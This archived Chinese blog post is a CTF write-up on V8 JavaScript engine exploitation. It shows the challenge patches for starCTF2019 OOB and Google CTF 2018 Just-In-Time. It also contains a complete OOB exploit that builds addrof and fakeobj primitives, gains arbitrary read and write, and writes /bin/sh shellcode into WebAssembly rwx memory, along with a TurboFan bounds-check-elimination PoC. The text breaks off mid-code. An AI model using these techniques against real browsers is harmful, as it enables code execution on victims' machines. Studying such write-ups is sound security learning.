---
title: V8 Pwn的学习
author: PuH4ck3rX
blog_name: PuH4ck3rX's Blog
blog_url: https://puh4ck3rx.github.io/
source_url: https://puh4ck3rx.github.io/2025/12/08/V8Pwn%E7%9A%84%E5%AD%A6%E4%B9%A0/index
published_at: '2025-12-08'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- V8
- Pwn
summary: 之前一直以为V8 Pwn是很高深莫测的东西，学了之后发现和PHP Pwn差不多，基本都是通过出题人自己定义的方法上的漏洞进行利用，php pwn是so的拓展，V8是diff文件。当然还有一些直接用CVE出题的 V8基础环境搭建和动态调试网上有很多写的很详细，这里就不详细讲了，主要注意一下js
  的object的结构体就行...
license: 版权归原作者所有
content_hash: sha256:3a05620c9a5e87a6bbfd747045a30e7059c29cf4c44194e37aaf91ad8e300cd0
---

> **原文标题**：V8 Pwn的学习
> **作者 / 博客**：PuH4ck3rX（[PuH4ck3rX's Blog](https://puh4ck3rx.github.io/)）
> **原文链接**：<https://puh4ck3rx.github.io/2025/12/08/V8Pwn%E7%9A%84%E5%AD%A6%E4%B9%A0/index>
> **发布日期**：2025-12-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

之前一直以为V8 Pwn是很高深莫测的东西，学了之后发现和PHP Pwn差不多，基本都是通过出题人自己定义的方法上的漏洞进行利用，php pwn是so的拓展，V8是diff文件。当然还有一些直接用CVE出题的

### V8基础

环境搭建和动态调试网上有很多写的很详细，这里就不详细讲了，主要注意一下js 的object的结构体就行

![img](./images/01.webp)

做题时一般出题人会给diff文件和对应的V8版本，退回到之前的版本加上diff文件构建就行

```
git reset --hard id
gclient sync
git apply < patch.diff
tools/dev/v8gen.py x64.debug
ninja -C out.gn/x64.debug d8
tools/dev/v8gen.py x64.release
ninja -C out.gn/x64.release d8
```

下面记录一下自己刷的V8题

### starCTF2019-OOB

```
fetch v8
cd v8
git reset --hard 6dc88c191f5ecc5389dc26efa3ca0907faef3598
gclient sync
git apply < oob.diff
tools/dev/v8gen.py x64.debug
ninja -C out.gn/x64.debug d8
tools/dev/v8gen.py x64.release
ninja -C out.gn/x64.release d8
```

```
diff --git a/src/bootstrapper.cc b/src/bootstrapper.cc
index b027d36..ef1002f 100644
--- a/src/bootstrapper.cc
+++ b/src/bootstrapper.cc
@@ -1668,6 +1668,8 @@ void Genesis::InitializeGlobal(Handle<JSGlobalObject> global_object,
                           Builtins::kArrayPrototypeCopyWithin, 2, false);
     SimpleInstallFunction(isolate_, proto, "fill",
                           Builtins::kArrayPrototypeFill, 1, false);
+    SimpleInstallFunction(isolate_, proto, "oob",
+                          Builtins::kArrayOob,2,false);
     SimpleInstallFunction(isolate_, proto, "find",
                           Builtins::kArrayPrototypeFind, 1, false);
     SimpleInstallFunction(isolate_, proto, "findIndex",
diff --git a/src/builtins/builtins-array.cc b/src/builtins/builtins-array.cc
index 8df340e..9b828ab 100644
--- a/src/builtins/builtins-array.cc
+++ b/src/builtins/builtins-array.cc
@@ -361,6 +361,27 @@ V8_WARN_UNUSED_RESULT Object GenericArrayPush(Isolate* isolate,
   return *final_length;
 }
 }  // namespace
+BUILTIN(ArrayOob){
+    uint32_t len = args.length();
+    if(len > 2) return ReadOnlyRoots(isolate).undefined_value();
+    Handle<JSReceiver> receiver;
+    ASSIGN_RETURN_FAILURE_ON_EXCEPTION(
+            isolate, receiver, Object::ToObject(isolate, args.receiver()));
+    Handle<JSArray> array = Handle<JSArray>::cast(receiver);
+    FixedDoubleArray elements = FixedDoubleArray::cast(array->elements());
+    uint32_t length = static_cast<uint32_t>(array->length()->Number());
+    if(len == 1){
+        //read
+        return *(isolate->factory()->NewNumber(elements.get_scalar(length)));
+    }else{
+        //write
+        Handle<Object> value;
+        ASSIGN_RETURN_FAILURE_ON_EXCEPTION(
+                isolate, value, Object::ToNumber(isolate, args.at<Object>(1)));
+        elements.set(length,value->Number());
+        return ReadOnlyRoots(isolate).undefined_value();
+    }
+}

 BUILTIN(ArrayPush) {
   HandleScope scope(isolate);
diff --git a/src/builtins/builtins-definitions.h b/src/builtins/builtins-definitions.h
index 0447230..f113a81 100644
--- a/src/builtins/builtins-definitions.h
+++ b/src/builtins/builtins-definitions.h
@@ -368,6 +368,7 @@ namespace internal {
   TFJ(ArrayPrototypeFlat, SharedFunctionInfo::kDontAdaptArgumentsSentinel)     \
   /* https://tc39.github.io/proposal-flatMap/#sec-Array.prototype.flatMap */   \
   TFJ(ArrayPrototypeFlatMap, SharedFunctionInfo::kDontAdaptArgumentsSentinel)  \
+  CPP(ArrayOob)                                                                \
                                                                                \
   /* ArrayBuffer */                                                            \
   /* ES #sec-arraybuffer-constructor */                                        \
diff --git a/src/compiler/typer.cc b/src/compiler/typer.cc
index ed1e4a5..c199e3a 100644
--- a/src/compiler/typer.cc
+++ b/src/compiler/typer.cc
@@ -1680,6 +1680,8 @@ Type Typer::Visitor::JSCallTyper(Type fun, Typer* t) {
       return Type::Receiver();
     case Builtins::kArrayUnshift:
       return t->cache_->kPositiveSafeInteger;
+    case Builtins::kArrayOob:
+      return Type::Receiver();

     // ArrayBuffer functions.
     case Builtins::kArrayBufferIsView:
```

diff文件定义了一个oob方法，漏洞点在将数组元素和数组长度混淆了，导致会溢出1的元素，有点像off by one

oob()无参数时会返回elements[length]的值，带参数时会将参数写入elements[length]

通过调试可以发现float类型和obj类型的数组他们的elements是挨着他们的map的，所以刚好可以泄露map和往map里写数据，这里就可以构造一个类型混淆，通过混淆float类型的数组为obj可以在任意地址伪造一个fake_obj，将obj类型的数组混淆为float可以泄露obj数组储存的对象的地址，那么这样就可以通过自己伪造一个数组然后控制element进行任意地址读写了，最后通过改ArrayBuffer的backing_store的地址 在WasmInstance开辟的rwx内存写shellcode

```
class Helpers {
  constructor() {
    this.buf = new ArrayBuffer(8)
    this.f64 = new Float64Array(this.buf)
    this.f32 = new Float32Array(this.buf)
    this.u32 = new Uint32Array(this.buf)
    this.u64 = new BigUint64Array(this.buf)
    this.i64 = new BigInt64Array(this.buf)

    this.state = {}
    this.i = 0
  }

  p(arg) {
    %DebugPrint(arg)
  }

  debug(arg) {
    %DebugPrint(arg)
    %SystemBreak()
  }

  stop() {
    %SystemBreak()
  }

  // float64 → uint64
  f64toi64(f) {
    this.f64[0] = f
    return this.u64[0]
  }

  // uint64 → float64
  i64tof64(i) {
    this.u64[0] = i
    return this.f64[0]
  }

  // float64 → int64
  f64toi64signed(f) {
    this.f64[0] = f
    return this.i64[0]
  }

  // int64 → float64
  i64tof64signed(i) {
    this.i64[0] = i
    return this.f64[0]
  }

  // float64 → low 32-bit
  f64toi32lo(f) {
    this.f64[0] = f
    return this.u32[0]
  }

  // float64 → high 32-bit
  f64toi32hi(f) {
    this.f64[0] = f
    return this.u32[1]
  }

  // two 32-bit → float64
  i32pairtof64(lo, hi) {
    this.u32[0] = lo >>> 0
    this.u32[1] = hi >>> 0
    return this.f64[0]
  }

  // int64 → low 32-bit
  i64to32lo(i) {
    this.i64[0] = i
    return this.u32[0]
  }

  // int64 → high 32-bit
  i64to32hi(i) {
    this.i64[0] = i
    return this.u32[1]
  }

  // float32 → int32
  f32toi32(f) {
    this.f32[0] = f
    return this.u32[0]
  }

  // int32 → float32
  i32tof32(i) {
    this.u32[0] = i
    return this.f32[0]
  }

  hex32(i) {
    return i.toString(16).padStart(8, "0")
  }

  hex64(i) {
    return i.toString(16).padStart(16, "0")
  }

  hexx(str, val) {
    console.log(`[*] ${str}: 0x${val.toString(16)}`)
  }

  printhex(val) {
    console.log("0x" + val.toString(16))
  }

  /* ------------------ GC / state ------------------ */

  add_ref(obj) {
    this.state[this.i++] = obj
  }

  gc() {
    new ArrayBuffer(0x7fe00000)
    new ArrayBuffer(0x7fe00000)
    new ArrayBuffer(0x7fe00000)
    new ArrayBuffer(0x7fe00000)
    new ArrayBuffer(0x7fe00000)
  }
}

let helper = new Helpers()

let obj = {}
let obj_list = [obj];
let float_list = [4.3];

let obj_list_map = obj_list.oob()
let float_list_map = float_list.oob()

function get_addr(obj){
  obj_list[0] = obj
  obj_list.oob(float_list_map)
  let res =  helper.f64toi64(obj_list[0]) - 1n
  obj_list.oob(obj_list_map)
  return res
}

function get_obj(addr){
  float_list[0] = helper.i64tof64(addr | 1n)
  float_list.oob(obj_list_map)
  let res = float_list[0]
  float_list.oob(float_list_map)
  return res
}

let evil_float_array = [
  float_list_map,                               //map
  helper.i64tof64(0n),                         //properties
  helper.i64tof64(0xdeadbeefn),               //elements*
  helper.i64tof64((0x80n << 32n) | 0n),      //lenth
  helper.i64tof64(0xdeadbeefn),
  helper.i64tof64(0xdeadbeefn),
]

let evil_float_array_addr = get_addr(evil_float_array)
let evil_float_array_elements_addr = evil_float_array_addr + 0x30n
let fake_obj = get_obj(evil_float_array_elements_addr)

function arb_write(addr,data){
  evil_float_array[2] = helper.i64tof64((addr - 0x10n) | 1n) //set fake_obj elements*
  fake_obj[0] = helper.i64tof64(data)
}

function arb_read(addr) {
  evil_float_array[2] = helper.i64tof64((addr - 0x10n) | 1n) //set fake_obj elements*
  return helper.f64toi64(fake_obj[0])
}

let data_buf = new ArrayBuffer(0x1000)
let data_view = new DataView(data_buf)
let backing_store_addr = get_addr(data_buf) + 0x20n

let wasm_code = new Uint8Array([
  0, 97, 115, 109, 1, 0, 0, 0, 1, 133, 128, 128, 128, 0, 1, 96, 0, 1, 127, 3, 130, 128, 128, 128, 0,
  1, 0, 4, 132, 128, 128, 128, 0, 1, 112, 0, 0, 5, 131, 128, 128, 128, 0, 1, 0, 1, 6, 129, 128, 128,
  128, 0, 0, 7, 145, 128, 128, 128, 0, 2, 6, 109, 101, 109, 111, 114, 121, 2, 0, 4, 109, 97, 105,
  110, 0, 0, 10, 142, 128, 128, 128, 0, 1, 136, 128, 128, 128, 0, 0, 65, 239, 253, 182, 245, 125,
  11,
])
let wasm_module = new WebAssembly.Module(wasm_code)
let wasm_instance = new WebAssembly.Instance(wasm_module)
let shell = wasm_instance.exports.main
let wasm_instance_addr = get_addr(wasm_instance)
let rwx_addr = arb_read(wasm_instance_addr + 0x88n)

let shellcode = [
    0x2fbb485299583b6an,
    0x5368732f6e69622fn,
    0x050f5e5457525f54n
];

arb_write(backing_store_addr,rwx_addr)

for (let i = 0; i < shellcode.length; i++) {
  data_view.setBigInt64(i * 8, shellcode[i], true)
}

shell()
```

### Google CTF 2018 Just-In-Time

这是一道关于Turbon Fan优化的漏洞利用

#### 环境搭建

```
git reset --hard e0a58f83255d1dae907e2ba4564ad8928a7dedf4
gclient sync
git apply < ./diff
tools/dev/v8gen.py x64.debug
ninja -C out.gn/x64.debug d8
```

下面是patch文件，如果报错可能是windows复制的，换行符转成linux的就行了

```
diff --git a/BUILD.gn b/BUILD.gn
index c6a58776cd..14c56d2910 100644
--- a/BUILD.gn
+++ b/BUILD.gn
@@ -1699,6 +1699,8 @@ v8_source_set("v8_base") {
     "src/compiler/dead-code-elimination.cc",
     "src/compiler/dead-code-elimination.h",
     "src/compiler/diamond.h",
+    "src/compiler/duplicate-addition-reducer.cc",
+    "src/compiler/duplicate-addition-reducer.h",
     "src/compiler/effect-control-linearizer.cc",
     "src/compiler/effect-control-linearizer.h",
     "src/compiler/escape-analysis-reducer.cc",
diff --git a/src/compiler/duplicate-addition-reducer.cc b/src/compiler/duplicate-addition-reducer.cc
new file mode 100644
index 0000000000..59e8437f3d
--- /dev/null
+++ b/src/compiler/duplicate-addition-reducer.cc
@@ -0,0 +1,71 @@
+// Copyright 2018 Google LLC
+//
+// Licensed under the Apache License, Version 2.0 (the "License");
+// you may not use this file except in compliance with the License.
+// You may obtain a copy of the License at
+//
+//      http://www.apache.org/licenses/LICENSE-2.0
+//
+// Unless required by applicable law or agreed to in writing, software
+// distributed under the License is distributed on an "AS IS" BASIS,
+// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
+// See the License for the specific language governing permissions and
+// limitations under the License.
+#include "src/compiler/duplicate-addition-reducer.h"
+
+#include "src/compiler/common-operator.h"
+#include "src/compiler/graph.h"
+#include "src/compiler/node-properties.h"
+
+namespace v8 {
+namespace internal {
+namespace compiler {
+
+DuplicateAdditionReducer::DuplicateAdditionReducer(Editor* editor, Graph* graph,
+                     CommonOperatorBuilder* common)
+    : AdvancedReducer(editor),
+      graph_(graph), common_(common) {}
+
+Reduction DuplicateAdditionReducer::Reduce(Node* node) {
+  switch (node->opcode()) {
+    case IrOpcode::kNumberAdd:
+      return ReduceAddition(node);
+    default:
+      return NoChange();
+  }
+}
+
+Reduction DuplicateAdditionReducer::ReduceAddition(Node* node) {
+  DCHECK_EQ(node->op()->ControlInputCount(), 0);
+  DCHECK_EQ(node->op()->EffectInputCount(), 0);
+  DCHECK_EQ(node->op()->ValueInputCount(), 2);
+
+  Node* left = NodeProperties::GetValueInput(node, 0);
+  if (left->opcode() != node->opcode()) {
+    return NoChange();
+  }
+
+  Node* right = NodeProperties::GetValueInput(node, 1);
+  if (right->opcode() != IrOpcode::kNumberConstant) {
+    return NoChange();
+  }
+
+  Node* parent_left = NodeProperties::GetValueInput(left, 0);
+  Node* parent_right = NodeProperties::GetValueInput(left, 1);
+  if (parent_right->opcode() != IrOpcode::kNumberConstant) {
+    return NoChange();
+  }
+
+  double const1 = OpParameter<double>(right->op());
+  double const2 = OpParameter<double>(parent_right->op());
+  Node* new_const = graph()->NewNode(common()->NumberConstant(const1+const2));
+
+  NodeProperties::ReplaceValueInput(node, parent_left, 0);
+  NodeProperties::ReplaceValueInput(node, new_const, 1);
+
+  return Changed(node);
+}
+
+}  // namespace compiler
+}  // namespace internal
+}  // namespace v8
diff --git a/src/compiler/duplicate-addition-reducer.h b/src/compiler/duplicate-addition-reducer.h
new file mode 100644
index 0000000000..7285f1ae3e
--- /dev/null
+++ b/src/compiler/duplicate-addition-reducer.h
@@ -0,0 +1,60 @@
+/*
+ * Copyright 2018 Google LLC
+ *
+ * Licensed under the Apache License, Version 2.0 (the "License");
+ * you may not use this file except in compliance with the License.
+ * You may obtain a copy of the License at
+ *
+ *      http://www.apache.org/licenses/LICENSE-2.0
+ *
+ * Unless required by applicable law or agreed to in writing, software
+ * distributed under the License is distributed on an "AS IS" BASIS,
+ * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
+ * See the License for the specific language governing permissions and
+ * limitations under the License.
+ */
+
+#ifndef V8_COMPILER_DUPLICATE_ADDITION_REDUCER_H_
+#define V8_COMPILER_DUPLICATE_ADDITION_REDUCER_H_
+
+#include "src/base/compiler-specific.h"
+#include "src/compiler/graph-reducer.h"
+#include "src/globals.h"
+#include "src/machine-type.h"
+
+namespace v8 {
+namespace internal {
+namespace compiler {
+
+// Forward declarations.
+class CommonOperatorBuilder;
+class Graph;
+
+class V8_EXPORT_PRIVATE DuplicateAdditionReducer final
+    : public NON_EXPORTED_BASE(AdvancedReducer) {
+ public:
+  DuplicateAdditionReducer(Editor* editor, Graph* graph,
+                      CommonOperatorBuilder* common);
+  ~DuplicateAdditionReducer() final {}
+
+  const char* reducer_name() const override { return "DuplicateAdditionReducer"; }
+
+  Reduction Reduce(Node* node) final;
+
+ private:
+  Reduction ReduceAddition(Node* node);
+
+  Graph* graph() const { return graph_;}
+  CommonOperatorBuilder* common() const { return common_; };
+
+  Graph* const graph_;
+  CommonOperatorBuilder* const common_;
+
+  DISALLOW_COPY_AND_ASSIGN(DuplicateAdditionReducer);
+};
+
+}  // namespace compiler
+}  // namespace internal
+}  // namespace v8
+
+#endif  // V8_COMPILER_DUPLICATE_ADDITION_REDUCER_H_
diff --git a/src/compiler/pipeline.cc b/src/compiler/pipeline.cc
index 5717c70348..8cca161ad5 100644
--- a/src/compiler/pipeline.cc
+++ b/src/compiler/pipeline.cc
@@ -27,6 +27,7 @@
 #include "src/compiler/constant-folding-reducer.h"
 #include "src/compiler/control-flow-optimizer.h"
 #include "src/compiler/dead-code-elimination.h"
+#include "src/compiler/duplicate-addition-reducer.h"
 #include "src/compiler/effect-control-linearizer.h"
 #include "src/compiler/escape-analysis-reducer.h"
 #include "src/compiler/escape-analysis.h"
@@ -1301,6 +1302,8 @@ struct TypedLoweringPhase {
                                data->jsgraph()->Dead());
     DeadCodeElimination dead_code_elimination(&graph_reducer, data->graph(),
                                               data->common(), temp_zone);
+    DuplicateAdditionReducer duplicate_addition_reducer(&graph_reducer, data->graph(),
+                                              data->common());
     JSCreateLowering create_lowering(&graph_reducer, data->dependencies(),
                                      data->jsgraph(), data->js_heap_broker(),
                                      data->native_context(), temp_zone);
@@ -1318,6 +1321,7 @@ struct TypedLoweringPhase {
                                          data->js_heap_broker(), data->common(),
                                          data->machine(), temp_zone);
     AddReducer(data, &graph_reducer, &dead_code_elimination);
+    AddReducer(data, &graph_reducer, &duplicate_addition_reducer);
     AddReducer(data, &graph_reducer, &create_lowering);
     AddReducer(data, &graph_reducer, &constant_folding_reducer);
     AddReducer(data, &graph_reducer, &typed_optimization);
```

#### 漏洞原因

patch在turboFan中的`TypedLoweringPhase`阶段添加了一种优化方式。

```
Reduction DuplicateAdditionReducer::Reduce(Node* node) {
  switch (node->opcode()) {
    case IrOpcode::kNumberAdd:
      return ReduceAddition(node);
    default:
      return NoChange();
  }
}

Reduction DuplicateAdditionReducer::ReduceAddition(Node* node) {
  DCHECK_EQ(node->op()->ControlInputCount(), 0);
  DCHECK_EQ(node->op()->EffectInputCount(), 0);
  DCHECK_EQ(node->op()->ValueInputCount(), 2);

  Node* left = NodeProperties::GetValueInput(node, 0);
  if (left->opcode() != node->opcode()) {
    return NoChange();
  }

  Node* right = NodeProperties::GetValueInput(node, 1);
  if (right->opcode() != IrOpcode::kNumberConstant) {
    return NoChange();
  }

  Node* parent_left = NodeProperties::GetValueInput(left, 0);
  Node* parent_right = NodeProperties::GetValueInput(left, 1);
  if (parent_right->opcode() != IrOpcode::kNumberConstant) {
    return NoChange();
  }

  double const1 = OpParameter<double>(right->op());
  double const2 = OpParameter<double>(parent_right->op());
  Node* new_const = graph()->NewNode(common()->NumberConstant(const1+const2));

  NodeProperties::ReplaceValueInput(node, parent_left, 0);
  NodeProperties::ReplaceValueInput(node, new_const, 1);

  return Changed(node);
}
```

这种优化把x+1+1优化成了x+2，看似不影响，但计算机不是数学，他们的底层不一样

```
x+1+1应该是
tmp = x+1
tmp + 1
x+2直接就是x+2
```

而根据浮点数的IEEE764标准 当一个浮点数越来越大时，有限的空间只能保留高位的数据，因此一旦浮点数的值超过某个界限时，低位数值将被舍弃，此时数值不能全部表示，存在精度丢失，下面拿python的来举例

![image-20251204044422366](./images/02.webp)

可以看到x+2可以被表示，但x+1不能被表示出来，而checkBounds检测数组越界会在TurboFan的SimplifiedLoweringPhase阶段根据索引和数组的范围被优化，如果索引最大值小于lenth的最小值checkBounds检测将会被优化掉

```
// Dispatching routine for visiting the node {node} with the usage {use}.
  // Depending on the operator, propagate new usage info to the inputs.
  void VisitNode(Node* node, Truncation truncation,
                SimplifiedLowering* lowering) {
    // Unconditionally eliminate unused pure nodes (only relevant if there's
    // a pure operation in between two effectful ones, where the last one
    // is unused).
    // Note: We must not do this for constants, as they are cached and we
    // would thus kill the cached {node} during lowering (i.e. replace all
    // uses with Dead), but at that point some node lowering might have
    // already taken the constant {node} from the cache (while it was in
    // a sane state still) and we would afterwards replace that use with
    // Dead as well.
    if (node->op()->ValueInputCount() > 0 &&
        node->op()->HasProperty(Operator::kPure)) {
      if (truncation.IsUnused()) return VisitUnused(node);
    }
    switch (node->opcode()) {
      // ...
        case IrOpcode::kCheckBounds: {
            const CheckParameters& p = CheckParametersOf(node->op());
            Type index_type = TypeOf(node->InputAt(0));
            Type length_type = TypeOf(node->InputAt(1));
            if (index_type.Is(Type::Integral32OrMinusZero())) {
              // Map -0 to 0, and the values in the [-2^31,-1] range to the
              // [2^31,2^32-1] range, which will be considered out-of-bounds
              // as well, because the {length_type} is limited to Unsigned31.
              VisitBinop(node, UseInfo::TruncatingWord32(),
                        MachineRepresentation::kWord32);
              if (lower() && lowering->poisoning_level_ ==
                                PoisoningMitigationLevel::kDontPoison) {
                // 可以看到，如果当前索引的最大值小于length的最小值，则表示当前索引的使用没有越界
                if (index_type.IsNone() || length_type.IsNone() ||
                    (index_type.Min() >= 0.0 &&
                    index_type.Max() < length_type.Min())) {
                  // The bounds check is redundant if we already know that
                  // the index is within the bounds of [0.0, length[.
                  // CheckBound将会被优化
                  DeferReplacement(node, node->InputAt(0));
                }
              }
            } else {
              VisitBinop(
                  node,
                  UseInfo::CheckedSigned32AsWord32(kIdentifyZeros, p.feedback()),
                  UseInfo::TruncatingWord32(), MachineRepresentation::kWord32);
            }
            return;
          }
    // ....
    }
    // ...
  }
```

下面用一个poc来演示一下

```
function f(x)
{
    const arr = [1.1, 2.2, 3.3, 4.4, 5.5]; // length => Range(5, 5)
    let t = (x == 1 ? 9007199254740992 : 9007199254740989);

    t = t + 1 + 1;
    /*  t =>
        Range(9007199254740991, 9007199254740992)
        but Range(9007199254740991, 9007199254740994)
    */
    t -= 9007199254740989;
    /*  t =>
        Range(2, 3)
        but Range(2, 5)
    */
    return arr[t];
}

console.log(f(1));
%OptimizeFunctionOnNextCall(f);
console.log(f(1));
```

![image-20251204045753268](./images/03.webp)

可以看到第一次未被优化时访问的实际时arr[3]，强制优化后因为TurboFan认为t最大值是3 Range(2, 3)，小于arr的最小值Range(5,5)

所以将checkBounds去掉了，然而patch在SimplifiedLoweringPhase阶段加的优化实际会将t变成5，也就造成了数组越界

可以看到checkBounds在SimplifiedLoweringPhase阶段被优化掉了

![image-20251204050741195](./images/04.webp)

优化掉之前

![image-20251204050912649](./images/05.webp)

优化掉之后

#### 具体利用

数组越界感觉可以像上一题那样直接打，但是实际调试下来有%DebugPrint的时候double array obj array的elements确实和map是紧贴的，但是不用%DebugPrint的时候他们之间并不相邻，貌似是%DebugPrint扰乱了内存布局，感觉挺玄学的

```
class Helpers {
  constructor() {
    this.buf = new ArrayBuffer(8)
    this.f64 = new Float64Array(this.buf)
    this.f32 = new Float32Array(this.buf)
    this.u32 = new Uint32Array(this.buf)
    this.u64 = new BigUint64Array(this.buf)
    this.i64 = new BigInt64Array(this.buf)

    this.state = {}
    this.i = 0
  }

  /* ------------------ Debug Helpers ------------------ */

  p(arg) {
    %DebugPrint(arg)
  }

  debug(arg) {
    %DebugPrint(arg)
    %SystemBreak()
  }

  stop() {
    %SystemBreak()
  }

  /* ------------------ Float <-> Int conversions ------------------ */

  // float64 → uint64
  f64toi64(f) {
    this.f64[0] = f
    return this.u64[0]
  }

  // uint64 → float64
  i64tof64(i) {
    this.u64[0] = i
    return this.f64[0]
  }

  // float64 → int64
  f64toi64signed(f) {
    this.f64[0] = f
    return this.i64[0]
  }

  // int64 → float64
  i64tof64signed(i) {
    this.i64[0] = i
    return this.f64[0]
  }

  // float64 → low 32-bit
  f64toi32lo(f) {
    this.f64[0] = f
    return this.u32[0]
  }

  // float64 → high 32-bit
  f64toi32hi(f) {
    this.f64[0] = f
    return this.u32[1]
  }

  // two 32-bit → float64
  i32pairtof64(lo, hi) {
    this.u32[0] = lo >>> 0
    this.u32[1] = hi >>> 0
    return this.f64[0]
  }

  // int64 → low 32-bit
  i64to32lo(i) {
    this.i64[0] = i
    return this.u32[0]
  }

  // int64 → high 32-bit
  i64to32hi(i) {
    this.i64[0] = i
    return this.u32[1]
  }

  // float32 → int32
  f32toi32(f) {
    this.f32[0] = f
    return this.u32[0]
  }

  // int32 → float32
  i32tof32(i) {
    this.u32[0] = i
    return this.f32[0]
  }

  /* ------------------ Logging helpers ------------------ */

  hex32(i) {
    return i.toString(16).padStart(8, "0")
  }

  hex64(i) {
    return i.toString(16).padStart(16, "0")
  }

  hexx(str, val) {
    console.log(`[*] ${str}: 0x${val.toString(16)}`)
  }

  printhex(val) {
    console.log("0x" + val.toString(16))
  }

  /* ------------------ GC / state ------------------ */

  add_ref(obj) {
    this.state[this.i++] = obj
  }

  gc() {
    new ArrayBuffer(0x7fe00000)
    new ArrayBuffer(0x7fe00000)
    new ArrayBuffer(0x7fe00000)
    new ArrayBuffer(0x7fe00000)
    new ArrayBuffer(0x7fe00000)
  }
}

helpers = new Helpers()

function f(a) {
  let double_arr = [0.0, 1.1, 2.2, 3.3, 4.4, 5.5, 6.6, 7.7, 8.8];
  let obj_arr = [{}];
  let x = a == 0 ? 9007199254740989 : 9007199254740992;
  let y = x + 1 + 1;
  let z = y - 9007199254740991; // Range(0,1) but Range(0,3)
  if (a != 0) {
    %DebugPrint(double_arr);
    %DebugPrint(obj_arr);
  }
}

for (let i = 0; i < 0x10000; i++)
  f(0);

f(1);
helpers.stop();
```

```
class Helpers {
  constructor() {
    this.buf = new ArrayBuffer(8)
    this.f64 = new Float64Array(this.buf)
    this.f32 = new Float32Array(this.buf)
    this.u32 = new Uint32Array(this.buf)
    this.u64 = new BigUint64Array(this.buf)
    this.i64 = new BigInt64Array(this.buf)

    this.state = {}
    this.i = 0
  }

  /* ------------------ Debug Helpers ------------------ */

  p(arg) {
    %DebugPrint(arg)
  }

  debug(arg) {
    %DebugPrint(arg)
    %SystemBreak()
  }

  stop() {
    %SystemBreak()
  }

  /* ------------------ Float <-> Int conversions ------------------ */

  // float64 → uint64
  f64toi64(f) {
    this.f64[0] = f
    return this.u64[0]
  }

  // uint64 → float64
  i64tof64(i) {
    this.u64[0] = i
    return this.f64[0]
  }

  // float64 → int64
  f64toi64signed(f) {
    this.f64[0] = f
    return this.i64[0]
  }

  // int64 → float64
  i64tof64signed(i) {
    this.i64[0] = i
    return this.f64[0]
  }

  // float64 → low 32-bit
  f64toi32lo(f) {
    this.f64[0] = f
    return this.u32[0]
  }

  // float64 → high 32-bit
  f64toi32hi(f) {
    this.f64[0] = f
    return this.u32[1]
  }

  // two 32-bit → float64
  i32pairtof64(lo, hi) {
    this.u32[0] = lo >>> 0
    this.u32[1] = hi >>> 0
    return this.f64[0]
  }

  // int64 → low 32-bit
  i64to32lo(i) {
    this.i64[0] = i
    return this.u32[0]
  }

  // int64 → high 32-bit
  i64to32hi(i) {
    this.i64[0] = i
    return this.u32[1]
  }

  // float32 → int32
  f32toi32(f) {
    this.f32[0] = f
    return this.u32[0]
  }

  // int32 → float32
  i32tof32(i) {
    this.u32[0] = i
    return this.f32[0]
  }

  /* ------------------ Logging helpers ------------------ */

  hex32(i) {
    return i.toString(16).padStart(8, "0")
  }

  hex64(i) {
    return i.toString(16).padStart(16, "0")
  }

  hexx(str, val) {
    console.log(`[*] ${str}: 0x${val.toString(16)}`)
  }

  printhex(val) {
    console.log("0x" + val.toString(16))
  }

  /* ------------------ GC / state ------------------ */

  add_ref(obj) {
    this.state[this.i++] = obj
  }

  gc() {
    new ArrayBuffer(0x7fe00000)
    new ArrayBuffer(0x7fe00000)
    new ArrayBuffer(0x7fe00000)
    new ArrayBuffer(0x7fe00000)
    new ArrayBuffer(0x7fe00000)
  }
}

helpers = new Helpers()

function f(x)
{
    const float_array = [1.1, 2.2, 3.3, 4.4, 5.5];
    let t = (x == 1 ? 9007199254740992 : 9007199254740989);
    t = t + 1 + 1;
    t -= 9007199254740989;
    //if(x == 1){
    //  %DebugPrint(float_array);
    //}
    return float_array[t];
}

console.log(f(1));
for (let i = 0; i < 100000000; i++)
  f(0);
float_map = helpers.f64toi64(f(1));
helpers.printhex(float_map);
console.log(f(1));
```

![image-20251204051408805](./images/06.webp)

0xdeadbeedbeadbeef肯定不是map，不过测试下来不过 `double_arr` 的 elements 始终在 `obj_arr` 的 elements 前面

那么可以通过越界double_arr读出obj_arr的elements，或者通过越界double_arr往obj_arr写一个地址然后通过obj_arr[idx]通过地址伪造出一个对象，也就是实现了addressOf和fakeObject，然后具体越界多少测的时候不能用%DebugPrint直接看elements，因为和实际利用的偏移不一样可以通过%DisassembleFunction(f)获得函数地址然后在在f函数加上一段对elements的操作(也就是访问数组元素)，在gdb中断点调试可以根据数组访问元素的相关汇编确定elements的地址然后算出偏移，实际算出是double_arr的idx为18时可以越界到obj_arr[0]

```
class Helpers {
  constructor() {
    this.buf = new ArrayBuffer(8);
    this.f64 = new Float64Array(this.buf);
    this.f32 = new Float32Array(this.buf);
    this.u32 = new Uint32Array(this.buf);
    this.u64 = new BigUint64Array(this.buf);
    this.i64 = new BigInt64Array(this.buf);

    this.state = {};
    this.i = 0;
  }

  // float64 → uint64
  f2i(x) {
    this.f64[0] = x;
    return this.u64[0];
  }

  // uint64 → float64
  i2f(x) {
    this.u64[0] = x;
    return this.f64[0];
  }

  // int to hex string
  hex(x) {
    return "0x" + x.toString(16);
  }

  // float to hex string
  f2h(x) {
    return this.hex(this.f2i(x));
  }

  // float to aligned address (clear low 2 bits)
  f2a(x) {
    return this.f2i(x) >> 2n << 2n;
  }

  // address to float (set low bit)
  a2f(x) {
    return this.i2f(x | 1n);
  }

  // float64 → int64 (signed)
  f2is(x) {
    this.f64[0] = x;
    return this.i64[0];
  }

  // int64 → float64 (signed)
  i2fs(x) {
    this.i64[0] = x;
    return this.f64[0];
  }

  // float64 → low 32-bit
  f2lo(x) {
    this.f64[0] = x;
    return this.u32[0];
  }

  // float64 → high 32-bit
  f2hi(x) {
    this.f64[0] = x;
    return this.u32[1];
  }

  // two 32-bit → float64
  i2f64(lo, hi) {
    this.u32[0] = lo >>> 0;
    this.u32[1] = hi >>> 0;
    return this.f64[0];
  }

  // int64 → low 32-bit
  i2lo(i) {
    return Number(i & 0xffffffffn);
  }

  // int64 → high 32-bit
  i2hi(i) {
    return Number(i >> 32n);
  }

  // float32 → int32
  f32toi32(f) {
    this.f32[0] = f;
    return this.u32[0];
  }

  // int32 → float32
  i32tof32(i) {
